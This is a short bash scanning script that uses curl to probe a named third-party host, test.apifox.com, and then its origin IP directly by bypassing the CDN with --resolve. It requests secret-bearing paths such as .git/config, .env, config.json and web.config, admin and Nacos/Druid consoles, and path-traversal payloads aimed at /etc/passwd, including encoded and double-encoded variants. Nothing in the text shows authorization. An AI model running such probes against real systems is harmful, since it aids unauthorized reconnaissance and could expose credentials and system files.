#!/bin/bash
paths=(
"/" "/help/" "/help/index.html" "/help/404.html" "/help/50x.html" "/help/robots.txt"
"/help/sitemap.xml" "/help/.git/config" "/help/.env" "/help/config.json" "/help/web.config"
"/help/index.html.bak" "/help/index.php" "/help/api" "/help/graphql"
"/api/v1" "/api/v1/" "/api/v1/health" "/api/" "/health" "/healthz" "/actuator/health"
"/swagger-ui/index.html" "/v3/api-docs" "/openapi.json" "/admin" "/login" "/user/login"
"/console" "/nacos" "/nacos/" "/druid/index.html" "/.well-known/security.txt"
"/crossdomain.xml" "/favicon.ico" "/robots.txt" "/sitemap.xml" "/help/../etc/passwd"
"/help/.%2e/.%2e/etc/passwd" "/help/%2e%2e/%2e%2e/etc/passwd"
)
echo "### CDN https://test.apifox.com"
for p in "${paths[@]}"; do
  r=$(curl -sS -k -m 6 -o /dev/null -w "%{http_code} %{size_download} %{redirect_url} %{content_type}" "https://test.apifox.com$p" 2>/dev/null)
  echo "$p | $r"
done
echo "### ORIGIN 112.124.65.225 with SNI/Host test.apifox.com"
for p in "/" "/help/index.html" "/help/.git/config" "/.env" "/api/v1" "/actuator/health" "/help/../etc/passwd" "/help/.%2e/.%2e/etc/passwd" "/help/%252e%252e/%252e%252e/etc/passwd" "/swagger-ui/index.html"; do
  r=$(curl -sS -k -m 6 --resolve test.apifox.com:443:112.124.65.225 -o /dev/null -w "%{http_code} %{size_download} %{redirect_url} %{content_type}" "https://test.apifox.com$p" 2>/dev/null)
  echo "O $p | $r"
done
echo DONE
